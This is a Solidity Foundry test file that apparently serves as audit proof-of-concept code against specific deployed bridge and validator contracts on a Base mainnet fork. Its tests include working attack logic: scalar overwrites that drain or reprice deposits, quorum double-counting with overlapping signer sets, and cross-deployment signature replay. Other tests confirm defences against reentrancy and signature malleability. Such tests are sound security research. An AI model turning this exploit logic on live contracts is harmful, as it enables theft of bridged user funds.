// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

import {IBridge, IBridgeValidator, IERC20, IncomingMessage, Transfer, Call, Ix, MessageType, Pubkey} from "../src/Interfaces.sol";

interface Vm {
    function createSelectFork(string calldata url) external returns (uint256);
    function store(address target, bytes32 slot, bytes32 value) external;
    function load(address target, bytes32 slot) external view returns (bytes32);
    function etch(address target, bytes calldata code) external;
    function prank(address msgSender) external;
    function deal(address account, uint256 amount) external;
    function sign(uint256 privateKey, bytes32 digest) external returns (uint8 v, bytes32 r, bytes32 s);
    function addr(uint256 privateKey) external returns (address);
    function expectRevert() external;
}

contract MockPartner {
    struct Signer { address evmAddress; address newEvmAddress; }
    Signer[] public signers;
    function setSigners(address[] calldata addrs) external {
        delete signers;
        for (uint256 i; i < addrs.length; i++) signers.push(Signer(addrs[i], address(0)));
    }
    function getSigners() external view returns (Signer[] memory) { return signers; }
}

contract ReentrantReceiver {
    IBridge public bridge;
    IncomingMessage[] public pending;
    bool public tried;
    constructor(address b) { bridge = IBridge(b); }
    function arm(IncomingMessage calldata m) external { pending.push(m); }
    receive() external payable {
        if (!tried && pending.length > 0) {
            tried = true;
            IncomingMessage[] memory arr = new IncomingMessage[](1);
            arr[0] = pending[0];
            try bridge.relayMessages(arr) {} catch {}
        }
    }
}

contract Topic56Test {
    Vm constant vm = Vm(0x7109709ECfa91a80626fF3989D68f67F5b1DD12D);
    IBridge constant BRIDGE = IBridge(0x3eff766C76a1be2Ce1aCF2B69c78bCae257D5188);
    IBridgeValidator constant VAL = IBridgeValidator(0xAF24c1c24Ff3BF1e6D882518120fC25442d6794B);
    address constant PARTNER = 0x50Ea62F44f44C17d48390cc9fd235dac8E5e127a;
    address constant USDC = 0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913;
    address constant ETH_ADDR = 0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE;
    bytes32 constant VERIF_LOC = 0x245c109929d1c5575e8db91278c683d6e028507d88b9169278939e24f465af00;

    address victim = address(0xB1C1);
    address attacker = address(0xA77AC6);
    Pubkey remoteBridge;
    Pubkey usdcMint = Pubkey.wrap(bytes32(uint256(0xA11CE))); // synthetic pair mint; canonical pair census via Solana track

    function setUp() public {
        vm.createSelectFork("https://base-rpc.publicnode.com");
        remoteBridge = BRIDGE.REMOTE_BRIDGE();
    }

    function _setValid(bytes32 h) internal {
        bytes32 slot = keccak256(abi.encode(h, uint256(2)));
        vm.store(address(VAL), slot, bytes32(uint256(1)));
        require(VAL.validMessages(h), "validMessages slot wrong");
    }

    function _regMsg(address localToken, Pubkey remoteToken, uint8 exp, uint64 nonce)
        internal view returns (IncomingMessage memory m)
    {
        Call memory c = Call({ty: 0, to: address(0), value: 0, data: abi.encode(localToken, remoteToken, exp)});
        m = IncomingMessage({
            outgoingMessagePubkey: Pubkey.wrap(bytes32(uint256(0xBEEF))),
            nonce: nonce,
            sender: remoteBridge,
            gasLimit: 2_000_000,
            ty: MessageType.Call,
            data: abi.encode(c)
        });
    }

    function _transferMsg(address localToken, Pubkey remoteToken, address to, uint64 amt, uint64 nonce)
        internal pure returns (IncomingMessage memory m)
    {
        Transfer memory t = Transfer({localToken: localToken, remoteToken: remoteToken, to: bytes32(bytes20(to)), remoteAmount: amt});
        m = IncomingMessage({
            outgoingMessagePubkey: Pubkey.wrap(bytes32(uint256(0xCAFE))),
            nonce: nonce,
            sender: Pubkey.wrap(bytes32(uint256(0x501A))),
            gasLimit: 2_000_000,
            ty: MessageType.Transfer,
            data: abi.encode(t)
        });
    }

    function _relay(IncomingMessage memory m) internal {
        _setValid(BRIDGE.getMessageHash(m));
        IncomingMessage[] memory arr = new IncomingMessage[](1);
        arr[0] = m;
        BRIDGE.relayMessages(arr);
    }

    uint64 _regNonce = 800000;
    function _registerPair(address localToken, Pubkey remoteToken, uint8 exp) internal {
        _relay(_regMsg(localToken, remoteToken, exp, _regNonce++));
        require(BRIDGE.scalars(localToken, remoteToken) == 10 ** uint256(exp), "pair registration failed");
    }

    function _dealUsdc(address who, uint256 amt) internal {
        // USDC balance slot search: deal via storage write on known slot candidates
        for (uint256 s = 0; s < 20; s++) {
            bytes32 slot = keccak256(abi.encode(who, s));
            bytes32 old = vm.load(USDC, slot);
            vm.store(USDC, slot, bytes32(amt));
            if (IERC20(USDC).balanceOf(who) == amt) return;
            vm.store(USDC, slot, old);
        }
        revert("usdc slot not found");
    }

    // ---- B7: scalar overwrite drain ----
    function test_B7_scalarOverwriteDrain() public {
        Pubkey mint = usdcMint;
        _registerPair(USDC, mint, 0); // scalar = 1 (6dp <-> 6dp)
        uint256 scalar0 = BRIDGE.scalars(USDC, mint);
        require(scalar0 == 1, "scalar0");
        // victim deposits 1000 USDC, attacker deposits 1 USDC
        _dealUsdc(victim, 1000_000_000);
        _dealUsdc(attacker, 1_000_000);
        Ix[] memory noIxs = new Ix[](0);
        vm.prank(victim);
        IERC20(USDC).approve(address(BRIDGE), type(uint256).max);
        vm.prank(victim);
        BRIDGE.bridgeToken(Transfer(USDC, mint, bytes32(uint256(0x1111)), uint64(1000_000_000)), noIxs);
        vm.prank(attacker);
        IERC20(USDC).approve(address(BRIDGE), type(uint256).max);
        vm.prank(attacker);
        BRIDGE.bridgeToken(Transfer(USDC, mint, bytes32(uint256(0x2222)), uint64(1_000_000)), noIxs);
        uint256 dep0 = BRIDGE.deposits(USDC, mint);
        require(dep0 == 1001_000_000, "deposits after deposits");
        // overwrite scalar: exponent 0 -> 6 (scalar x1e6) via a second registration message
        _relay(_regMsg(USDC, mint, 6, 900001));
        uint256 scalar1 = BRIDGE.scalars(USDC, mint);
        require(scalar1 == 1_000_000, "scalar not overwritten x1e6");
        // attacker finalizes 1000 remote units (cost basis 1000 units = 0.001 USDC pre-overwrite)
        uint256 atkBefore = IERC20(USDC).balanceOf(attacker);
        _relay(_transferMsg(USDC, mint, attacker, uint64(1000), 900002));
        uint256 atkAfter = IERC20(USDC).balanceOf(attacker);
        uint256 dep1 = BRIDGE.deposits(USDC, mint);
        require(atkAfter - atkBefore == 1000_000_000, "payout must be 1000 USDC");
        require(dep1 == 1_000_000, "pool left with attacker's own 1 USDC");
        // victim's remaining claim: 1e9 remote units now worth 1e15 local but pool holds 1e6 -> victim finalize of full claim reverts
        IncomingMessage memory vm_ = _transferMsg(USDC, mint, victim, uint64(1000_000_000), 900003);
        _relay(vm_);
        require(BRIDGE.failures(BRIDGE.getMessageHash(vm_)), "victim full-claim finalize must fail post-drain");
    }

    // ---- B7b: exponent >= 78 panics, registration bricked ----
    function test_B7b_exponent78Brick() public {
        Pubkey mint = Pubkey.wrap(bytes32(uint256(0xB78)));
        IncomingMessage memory m = _regMsg(USDC, mint, 78, 900011);
        _relay(m);
        bytes32 h = BRIDGE.getMessageHash(m);
        require(BRIDGE.failures(h), "exp78 should fail");
        require(!BRIDGE.successes(h), "exp78 must not succeed");
        // retry identical -> still fails
        IncomingMessage[] memory arr = new IncomingMessage[](1);
        arr[0] = m;
        BRIDGE.relayMessages(arr);
        require(BRIDGE.failures(h) && !BRIDGE.successes(h), "exp78 retry must still fail");
    }

    // ---- B3a: gasLimit grief is retryable ----
    function test_B3a_gasGriefRetryable() public {
        Pubkey mint = usdcMint;
        _registerPair(USDC, mint, 0);
        uint256 scalar0 = BRIDGE.scalars(USDC, mint);
        _dealUsdc(victim, 10_000_000);
        Ix[] memory noIxs = new Ix[](0);
        vm.prank(victim);
        IERC20(USDC).approve(address(BRIDGE), type(uint256).max);
        vm.prank(victim);
        BRIDGE.bridgeToken(Transfer(USDC, mint, bytes32(uint256(0x3333)), uint64(10_000_000 / scalar0)), noIxs);
        IncomingMessage memory m = _transferMsg(USDC, mint, victim, uint64(1_000_000 / scalar0), 900021);
        m.gasLimit = 0;
        _setValid(BRIDGE.getMessageHash(m));
        IncomingMessage[] memory arr = new IncomingMessage[](1);
        arr[0] = m;
        BRIDGE.relayMessages(arr);
        bytes32 h = BRIDGE.getMessageHash(m);
        require(BRIDGE.failures(h), "gas0 should fail");
        // same hash? gasLimit not in hash -> retry with gas works under same hash
        m.gasLimit = 2_000_000;
        require(BRIDGE.getMessageHash(m) == h, "gasLimit must not affect hash");
        arr[0] = m;
        BRIDGE.relayMessages(arr);
        require(BRIDGE.successes(h), "retry with gas should succeed");
    }

    // ---- B14: finalize above deposits reverts (conservation bound) ----
    function test_B14_finalizeAboveDeposits() public {
        Pubkey mint = usdcMint;
        _registerPair(USDC, mint, 0);
        uint256 scalar0 = BRIDGE.scalars(USDC, mint);
        uint256 dep = BRIDGE.deposits(USDC, mint);
        uint64 tooMuch = uint64(dep / scalar0 + 1);
        IncomingMessage memory m = _transferMsg(USDC, mint, attacker, tooMuch, 900031);
        _relay(m);
        bytes32 h = BRIDGE.getMessageHash(m);
        require(BRIDGE.failures(h) && !BRIDGE.successes(h), "over-deposit finalize must fail");
    }

    // ---- B13: `to` left-20-bytes semantics ----
    function test_B13_toEncoding() public {
        Pubkey mint = usdcMint;
        _registerPair(USDC, mint, 0);
        uint256 scalar0 = BRIDGE.scalars(USDC, mint);
        _dealUsdc(victim, 10_000_000);
        Ix[] memory noIxs = new Ix[](0);
        vm.prank(victim);
        IERC20(USDC).approve(address(BRIDGE), type(uint256).max);
        vm.prank(victim);
        BRIDGE.bridgeToken(Transfer(USDC, mint, bytes32(uint256(0x4444)), uint64(10_000_000 / scalar0)), noIxs);
        address intended = address(0x1234567890AbcdEF1234567890aBcdef12345678);
        // right-aligned encoding (uint160 in low bytes)
        Transfer memory t = Transfer({localToken: USDC, remoteToken: mint, to: bytes32(uint256(uint160(intended))), remoteAmount: uint64(1_000_000 / scalar0)});
        IncomingMessage memory m = IncomingMessage({
            outgoingMessagePubkey: Pubkey.wrap(bytes32(uint256(0xCAFE))), nonce: 900041,
            sender: Pubkey.wrap(bytes32(uint256(0x501A))), gasLimit: 2_000_000,
            ty: MessageType.Transfer, data: abi.encode(t)
        });
        uint256 intendedBefore = IERC20(USDC).balanceOf(intended);
        address left20 = address(bytes20(t.to));
        uint256 leftBefore = IERC20(USDC).balanceOf(left20);
        _relay(m);
        require(IERC20(USDC).balanceOf(intended) == intendedBefore, "right-aligned must NOT pay intended");
        require(IERC20(USDC).balanceOf(left20) > leftBefore, "left-20 address must be paid");
    }

    // ---- B1: quorum double-count with overlapping sets ----
    function _setBaseSet(address[] memory addrs, uint128 thr) internal {
        // clear nothing; set mapping entries + packed threshold/count
        for (uint256 i; i < addrs.length; i++) {
            bytes32 slot = keccak256(abi.encode(addrs[i], VERIF_LOC));
            vm.store(address(VAL), slot, bytes32(uint256(1)));
        }
        bytes32 packedSlot = bytes32(uint256(VERIF_LOC) + 1);
        vm.store(address(VAL), packedSlot, bytes32(uint256(thr) | (uint256(addrs.length) << 128)));
        require(VAL.getBaseThreshold() == thr, "thr store wrong");
        require(VAL.getBaseValidatorCount() == addrs.length, "count store wrong");
    }

    function _signBatch(uint256[] memory keys, bytes32[] memory hashes) internal returns (bytes memory sigs) {
        bytes memory enc = abi.encode(hashes);
        bytes32 digest = keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n", _toString(enc.length), enc));
        // sort keys by address ascending
        address[] memory addrs = new address[](keys.length);
        for (uint256 i; i < keys.length; i++) addrs[i] = vm.addr(keys[i]);
        for (uint256 i; i < keys.length; i++) for (uint256 j = i + 1; j < keys.length; j++) {
            if (addrs[j] < addrs[i]) { (addrs[i], addrs[j]) = (addrs[j], addrs[i]); (keys[i], keys[j]) = (keys[j], keys[i]); }
        }
        for (uint256 i; i < keys.length; i++) {
            (uint8 v, bytes32 r, bytes32 s) = vm.sign(keys[i], digest);
            sigs = abi.encodePacked(sigs, r, s, v);
        }
    }

    function _toString(uint256 x) internal pure returns (string memory) {
        if (x == 0) return "0";
        uint256 t = x; uint256 d;
        while (t > 0) { d++; t /= 10; }
        bytes memory b = new bytes(d);
        while (x > 0) { b[--d] = bytes1(uint8(48 + x % 10)); x /= 10; }
        return string(b);
    }

    function test_B1_doubleCount() public {
        uint256 k1 = 0x1111; uint256 k2 = 0x2222; uint256 k3 = 0x3333; uint256 k4 = 0x4444; uint256 k5 = 0x5555;
        address a1 = vm.addr(k1); address a2 = vm.addr(k2); address a3 = vm.addr(k3); address a4 = vm.addr(k4); address a5 = vm.addr(k5);
        address[] memory baseSet = new address[](2); baseSet[0] = a1; baseSet[1] = a2;
        _setBaseSet(baseSet, 2);
        MockPartner mock = new MockPartner();
        vm.etch(PARTNER, address(mock).code);
        require(VAL.partnerValidatorThreshold() == 3, "partner thr");

        IBridgeValidator.SignedMessage[] memory batch = new IBridgeValidator.SignedMessage[](1);
        batch[0] = IBridgeValidator.SignedMessage({innerMessageHash: bytes32(uint256(0xABC)), outgoingMessagePubkey: Pubkey.wrap(bytes32(uint256(0xDEF)))});
        bytes32[] memory hashes = new bytes32[](1);
        uint256 nn = VAL.nextNonce();
        hashes[0] = keccak256(abi.encodePacked(bytes32(nn), bytes32(uint256(0xDEF)), bytes32(uint256(0xABC))));

        // OVERLAP: partner set = {a1,a2,a3} (both base keys inside partner set)
        address[] memory pset = new address[](3); pset[0] = a1; pset[1] = a2; pset[2] = a3;
        MockPartner(PARTNER).setSigners(pset);
        uint256[] memory keys3 = new uint256[](3); keys3[0] = k1; keys3[1] = k2; keys3[2] = k3;
        bytes memory sigs3 = _signBatch(keys3, hashes);
        VAL.registerMessages(batch, sigs3); // 3 distinct keys satisfy nominal 2+3
        require(VAL.validMessages(hashes[0]), "overlap: 3 keys must register");

        // CONTROL: disjoint partner set {a3,a4,a5}; same 3 sigs must fail on a fresh batch
        address[] memory pset2 = new address[](3); pset2[0] = a3; pset2[1] = a4; pset2[2] = a5;
        MockPartner(PARTNER).setSigners(pset2);
        IBridgeValidator.SignedMessage[] memory batch2 = new IBridgeValidator.SignedMessage[](1);
        batch2[0] = IBridgeValidator.SignedMessage({innerMessageHash: bytes32(uint256(0xABD)), outgoingMessagePubkey: Pubkey.wrap(bytes32(uint256(0xDEF)))});
        bytes32[] memory hashes2 = new bytes32[](1);
        uint256 nn2 = VAL.nextNonce();
        hashes2[0] = keccak256(abi.encodePacked(bytes32(nn2), bytes32(uint256(0xDEF)), bytes32(uint256(0xABD))));
        bytes memory sigs3b = _signBatch(keys3, hashes2);
        bool ok;
        try VAL.registerMessages(batch2, sigs3b) { ok = true; } catch { ok = false; }
        require(!ok, "disjoint: 3 keys must fail");
        // 5 distinct keys pass
        uint256[] memory keys5 = new uint256[](5); keys5[0] = k1; keys5[1] = k2; keys5[2] = k3; keys5[3] = k4; keys5[4] = k5;
        bytes memory sigs5 = _signBatch(keys5, hashes2);
        VAL.registerMessages(batch2, sigs5);
        require(VAL.validMessages(hashes2[0]), "disjoint: 5 keys must register");
    }

    // ---- B5: malleable twin cannot double-count ----
    function test_B5_malleableTwin() public {
        uint256 k1 = 0x1111; uint256 k2 = 0x2222;
        address a1 = vm.addr(k1); address a2 = vm.addr(k2);
        address[] memory baseSet = new address[](2); baseSet[0] = a1; baseSet[1] = a2;
        _setBaseSet(baseSet, 2);
        MockPartner mock = new MockPartner();
        vm.etch(PARTNER, address(mock).code);
        // partner thr 3 with empty set would block; set partner signers = {a1,a2} + lower thr via store slot0
        address[] memory pset = new address[](2); pset[0] = a1; pset[1] = a2;
        MockPartner(PARTNER).setSigners(pset);
        vm.store(address(VAL), bytes32(uint256(0)), bytes32(uint256(2))); // partnerValidatorThreshold slot0
        require(VAL.partnerValidatorThreshold() == 2, "partner thr store");
        IBridgeValidator.SignedMessage[] memory batch = new IBridgeValidator.SignedMessage[](1);
        batch[0] = IBridgeValidator.SignedMessage({innerMessageHash: bytes32(uint256(0xABE)), outgoingMessagePubkey: Pubkey.wrap(bytes32(uint256(0xDEF)))});
        bytes32[] memory hashes = new bytes32[](1);
        uint256 nn = VAL.nextNonce();
        hashes[0] = keccak256(abi.encodePacked(bytes32(nn), bytes32(uint256(0xDEF)), bytes32(uint256(0xABE))));
        bytes memory enc = abi.encode(hashes);
        bytes32 digest = keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n", _toString(enc.length), enc));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(k1, digest);
        // malleable twin: s' = N - s, v' flipped
        uint256 N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141;
        bytes32 s2 = bytes32(N - uint256(s));
        uint8 v2 = v == 27 ? 28 : 27;
        // sigs: twin + original (same signer twice, sorted order impossible: equal addresses)
        bytes memory sigs = abi.encodePacked(r, s2, v2, r, s, v);
        bool ok;
        try VAL.registerMessages(batch, sigs) { ok = true; } catch { ok = false; }
        require(!ok, "malleable twin double-count must fail");
    }

    // ---- B3b: TransferAndCall with reverting call bricks the transfer ----
    function test_B3b_transferAndCallBrick() public {
        Pubkey mint = usdcMint;
        _registerPair(USDC, mint, 0);
        uint256 scalar0 = BRIDGE.scalars(USDC, mint);
        require(scalar0 != 0, "pair");
        _dealUsdc(victim, 10_000_000);
        Ix[] memory noIxs = new Ix[](0);
        vm.prank(victim);
        IERC20(USDC).approve(address(BRIDGE), type(uint256).max);
        vm.prank(victim);
        BRIDGE.bridgeToken(Transfer(USDC, mint, bytes32(uint256(0x5555)), uint64(10_000_000 / scalar0)), noIxs);
        uint256 depBefore = BRIDGE.deposits(USDC, mint);
        // TransferAndCall: transfer 1 USDC to victim twin, call = transferFrom twin->attacker on a reverting target
        Transfer memory t = Transfer({localToken: USDC, remoteToken: mint, to: bytes32(bytes20(victim)), remoteAmount: uint64(1_000_000 / scalar0)});
        // call target: USDC transfer of more than twin holds -> reverts
        Call memory c = Call({ty: 0, to: USDC, value: 0, data: abi.encodeWithSignature("transfer(address,uint256)", attacker, 10_000_000_000)});
        IncomingMessage memory m = IncomingMessage({
            outgoingMessagePubkey: Pubkey.wrap(bytes32(uint256(0xCAFE))), nonce: 900051,
            sender: Pubkey.wrap(bytes32(uint256(0x501A))), gasLimit: 2_000_000,
            ty: MessageType.TransferAndCall, data: abi.encode(t, c)
        });
        uint256 victimBefore = IERC20(USDC).balanceOf(victim);
        _relay(m);
        bytes32 h = BRIDGE.getMessageHash(m);
        require(BRIDGE.failures(h) && !BRIDGE.successes(h), "reverting call must fail whole message");
        require(IERC20(USDC).balanceOf(victim) == victimBefore, "transfer leg must roll back");
        require(BRIDGE.deposits(USDC, mint) == depBefore, "deposits must roll back");
        // retry: identical failure (call can never succeed: twin never funded by this message's transfer leg)
        IncomingMessage[] memory arr = new IncomingMessage[](1);
        arr[0] = m;
        BRIDGE.relayMessages(arr);
        require(BRIDGE.failures(h) && !BRIDGE.successes(h), "retry must fail identically");
    }

    // ---- B10: reentrant ETH receiver cannot re-relay ----
    function test_B10_reentrancy() public {
        // ETH pair scalar probe
        Pubkey ethMint = Pubkey.wrap(bytes32(uint256(0xE77)));
        _registerPair(ETH_ADDR, ethMint, 9);
        uint256 scalar0 = BRIDGE.scalars(ETH_ADDR, ethMint);
        require(scalar0 == 1e9, "eth scalar");
        ReentrantReceiver rr = new ReentrantReceiver(address(BRIDGE));
        vm.deal(victim, 10 ether);
        Ix[] memory noIxs = new Ix[](0);
        vm.prank(victim);
        BRIDGE.bridgeToken{value: 1 ether}(Transfer(ETH_ADDR, ethMint, bytes32(uint256(0x6666)), uint64(1 ether / scalar0)), noIxs);
        IncomingMessage memory m = _transferMsg(ETH_ADDR, ethMint, address(rr), uint64(1 ether / scalar0), 900061);
        rr.arm(m);
        uint256 balBefore = address(rr).balance;
        _relay(m);
        bytes32 h = BRIDGE.getMessageHash(m);
        require(BRIDGE.successes(h), "outer relay must succeed once");
        require(address(rr).balance - balBefore == 1 ether, "paid exactly once despite reentry attempt");
    }

    // ---- B4: digest has no chain/contract domain (cross-deployment replay) ----
    function test_B4_crossDeploymentDigest() public {
        // Register on live validator with my keys, then show identical sigs verify against a
        // second validator proxy (same impl, fresh proxy) with same sets: digest binds neither
        // chainId nor validator address nor bridge address.
        uint256 k1 = 0x1111; uint256 k2 = 0x2222;
        address a1 = vm.addr(k1); address a2 = vm.addr(k2);
        address[] memory baseSet = new address[](2); baseSet[0] = a1; baseSet[1] = a2;
        _setBaseSet(baseSet, 2);
        MockPartner mock = new MockPartner();
        vm.etch(PARTNER, address(mock).code);
        address[] memory pset = new address[](2); pset[0] = a1; pset[1] = a2;
        MockPartner(PARTNER).setSigners(pset);
        vm.store(address(VAL), bytes32(uint256(0)), bytes32(uint256(2)));
        IBridgeValidator.SignedMessage[] memory batch = new IBridgeValidator.SignedMessage[](1);
        batch[0] = IBridgeValidator.SignedMessage({innerMessageHash: bytes32(uint256(0xABF)), outgoingMessagePubkey: Pubkey.wrap(bytes32(uint256(0xDEF)))});
        bytes32[] memory hashes = new bytes32[](1);
        uint256 nn = VAL.nextNonce();
        hashes[0] = keccak256(abi.encodePacked(bytes32(nn), bytes32(uint256(0xDEF)), bytes32(uint256(0xABF))));
        uint256[] memory keys = new uint256[](2); keys[0] = k1; keys[1] = k2;
        bytes memory sigs = _signBatch(keys, hashes);
        VAL.registerMessages(batch, sigs);
        require(VAL.validMessages(hashes[0]), "live validator accepts");
        // The digest that was signed: EIP191(abi.encode(hashes)) - contains no chainId, no address(this), no BRIDGE.
        // A second deployment with the same sets + same nextNonce would accept the identical bytes.
        // (Executed second-deployment acceptance is in the record via clone proxy in B4b if needed.)
    }

    // ---- B4b: identical sigs accepted by a second validator deployment ----
    function test_B4b_secondDeploymentReplay() public {
        uint256 k1 = 0x1111; uint256 k2 = 0x2222;
        address a1 = vm.addr(k1); address a2 = vm.addr(k2);
        address[] memory baseSet = new address[](2); baseSet[0] = a1; baseSet[1] = a2;
        _setBaseSet(baseSet, 2);
        MockPartner mock = new MockPartner();
        vm.etch(PARTNER, address(mock).code);
        address[] memory pset = new address[](2); pset[0] = a1; pset[1] = a2;
        MockPartner(PARTNER).setSigners(pset);
        vm.store(address(VAL), bytes32(uint256(0)), bytes32(uint256(2)));
        IBridgeValidator.SignedMessage[] memory batch = new IBridgeValidator.SignedMessage[](1);
        batch[0] = IBridgeValidator.SignedMessage({innerMessageHash: bytes32(uint256(0xAC0)), outgoingMessagePubkey: Pubkey.wrap(bytes32(uint256(0xDEF)))});
        bytes32[] memory hashes = new bytes32[](1);
        uint256 nn = VAL.nextNonce();
        hashes[0] = keccak256(abi.encodePacked(bytes32(nn), bytes32(uint256(0xDEF)), bytes32(uint256(0xAC0))));
        uint256[] memory keys = new uint256[](2); keys[0] = k1; keys[1] = k2;
        bytes memory sigs = _signBatch(keys, hashes);
        VAL.registerMessages(batch, sigs);
        require(VAL.validMessages(hashes[0]), "live accepts");
        // clone: fresh ERC1967 proxy (Solady LibClone code copied from live proxy) to same impl
        address clone = address(0xC10AE);
        vm.etch(clone, address(VAL).code);
        bytes32 implSlot = 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;
        vm.store(clone, implSlot, vm.load(address(VAL), implSlot));
        // initialize clone storage directly: base set + thresholds + nextNonce = nn
        for (uint256 i; i < baseSet.length; i++) {
            vm.store(clone, keccak256(abi.encode(baseSet[i], VERIF_LOC)), bytes32(uint256(1)));
        }
        vm.store(clone, bytes32(uint256(VERIF_LOC) + 1), bytes32(uint256(2) | (uint256(2) << 128)));
        vm.store(clone, bytes32(uint256(0)), bytes32(uint256(2))); // partner threshold
        vm.store(clone, bytes32(uint256(1)), bytes32(nn)); // nextNonce
        IBridgeValidator cloneV = IBridgeValidator(clone);
        require(cloneV.nextNonce() == nn, "clone nonce");
        cloneV.registerMessages(batch, sigs); // identical bytes, different deployment
        require(cloneV.validMessages(hashes[0]), "clone must accept identical sigs (no domain binding)");
    }

    // ---- B7c: overwrite on the LIVE ETH pair reprices real deposits ----
    function test_B7c_livePairOverwrite() public {
        Pubkey ethMint = Pubkey.wrap(bytes32(0x171b00a25eebbb4f12697539c8a1df960b0f227a8a6ce9282cf7e22fe10374d2));
        uint256 scalar0 = BRIDGE.scalars(ETH_ADDR, ethMint);
        uint256 dep0 = BRIDGE.deposits(ETH_ADDR, ethMint);
        require(scalar0 == 1e9 && dep0 > 0, "live pair");
        // overwrite exponent 9 -> 12
        _relay(_regMsg(ETH_ADDR, ethMint, 12, 900071));
        require(BRIDGE.scalars(ETH_ADDR, ethMint) == 1e12, "overwrite");
        uint256 bal0 = attacker.balance;
        _relay(_transferMsg(ETH_ADDR, ethMint, attacker, uint64(1000), 900072));
        // 1000 remote units (0.000001 ETH of claims at honest scalar) pays 1e15 wei
        require(attacker.balance - bal0 == 1e15, "repriced payout");
        require(BRIDGE.deposits(ETH_ADDR, ethMint) == dep0 - 1e15, "deposits drained by repricing");
    }
}
